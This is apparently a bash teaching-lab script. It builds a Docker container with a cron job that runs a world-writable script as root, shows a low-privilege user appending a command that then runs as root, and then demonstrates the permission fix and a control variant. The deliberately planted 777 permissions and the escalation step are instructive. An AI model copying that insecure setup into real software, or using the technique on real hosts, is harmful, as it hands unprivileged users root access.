#!/usr/bin/env bash
set -euo pipefail
cd "$(dirname "$0")"
source ../../common/lib.sh

NAME=cronlab

case "${1:-help}" in
  setup)
    need docker
    say "1a. Start the container"
    docker run -d --name "$NAME" ubuntu:22.04 sleep infinity
    say "1b. Install cron (may take a minute)"
    docker exec "$NAME" bash -c 'apt-get update -qq && apt-get install -y -qq cron > /dev/null'
    say "1c. Create user alice, the world-writable script and the root cron job; start cron"
    docker exec "$NAME" bash -c '
      useradd -m alice
      mkdir -p /opt/scripts
      printf "#!/bin/bash\necho cleanup ran >> /var/log/cleanup.log\n" > /opt/scripts/cleanup.sh
      chmod 777 /opt/scripts/cleanup.sh
      echo "* * * * * root /opt/scripts/cleanup.sh" > /etc/cron.d/cleanup
      cron'
    echo "Setup done."
    ;;
  inspect)
    say "2. The two conditions"
    docker exec "$NAME" cat /etc/cron.d/cleanup
    docker exec "$NAME" ls -l /opt/scripts/cleanup.sh
    echo "Expected: the job runs as root, and the script is -rwxrwxrwx (anyone can change it)."
    ;;
  attack)
    say "3a. Append a line to the script as the low-privilege user alice"
    docker exec -u alice "$NAME" bash -c 'echo "id > /tmp/proof.txt" >> /opt/scripts/cleanup.sh'
    say "3b. Waiting 70 seconds for cron to run the script (this is normal)"
    sleep 70
    say "3c. Read the proof file"
    docker exec "$NAME" cat /tmp/proof.txt
    echo "Expected: uid=0(root) ... A command alice wrote was run by cron as root."
    ;;
  fix)
    say "4. Fix the permissions, then try the attack again"
    docker exec "$NAME" chmod 755 /opt/scripts/cleanup.sh
    docker exec -u alice "$NAME" bash -c 'echo "id > /tmp/proof2.txt" >> /opt/scripts/cleanup.sh' \
      || echo "Expected: Permission denied. The fix worked."
    ;;
  variant)
    say "5. Run the job as alice instead of root, with the script writable again"
    docker exec "$NAME" sed -i 's/ root / alice /' /etc/cron.d/cleanup
    docker exec "$NAME" chmod 777 /opt/scripts/cleanup.sh
    docker exec -u alice "$NAME" bash -c 'echo "id > /tmp/proof3.txt" >> /opt/scripts/cleanup.sh'
    echo "Waiting 70 seconds for cron..."
    sleep 70
    docker exec "$NAME" cat /tmp/proof3.txt
    echo "Expected: uid=1000(alice) (or similar), NOT uid=0. Both conditions are needed for root."
    ;;
  cleanup)
    docker rm -f "$NAME"
    ;;
  *)
    echo "Usage: ./lab.sh setup | inspect | attack | fix | variant | cleanup"
    echo "Run them in that order. 'attack' and 'variant' each pause about 70 seconds."
    ;;
esac
